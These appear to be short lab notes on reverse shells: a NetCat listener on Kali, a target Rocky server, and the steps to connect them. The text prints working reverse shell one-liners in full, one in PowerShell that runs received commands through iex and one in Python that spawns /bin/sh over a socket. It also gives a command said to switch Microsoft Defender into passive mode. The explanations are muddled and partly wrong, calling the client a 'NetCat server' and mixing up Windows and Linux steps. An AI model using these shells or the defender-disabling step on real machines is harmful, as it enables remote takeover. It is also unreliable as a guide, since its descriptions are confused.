First you need to create a listener and a target for the listener to attack. This is done by first create a NC listern on port 4449/tcp and then ssh into the attack server 10.0.17.208. Once you are on the Rocky sever, you use a bash reverse shell to connect to the listener.

The following line of code is given to us in order to make a NetCat server: 
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.138','4449'); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()".

The following command, mdatp config passive-mode --value [enabled\|disabled], allows for the Windows Protection interface to be turned on or off, depending on what you need to do. Once this is turned off you can run the following code to start the listener on Kali... nc -nlv -p 4449.

The following one-liner can be used to start the NetCat process that you can use to connect to the machine to start the reverse shell... 
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<ip>",<port>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

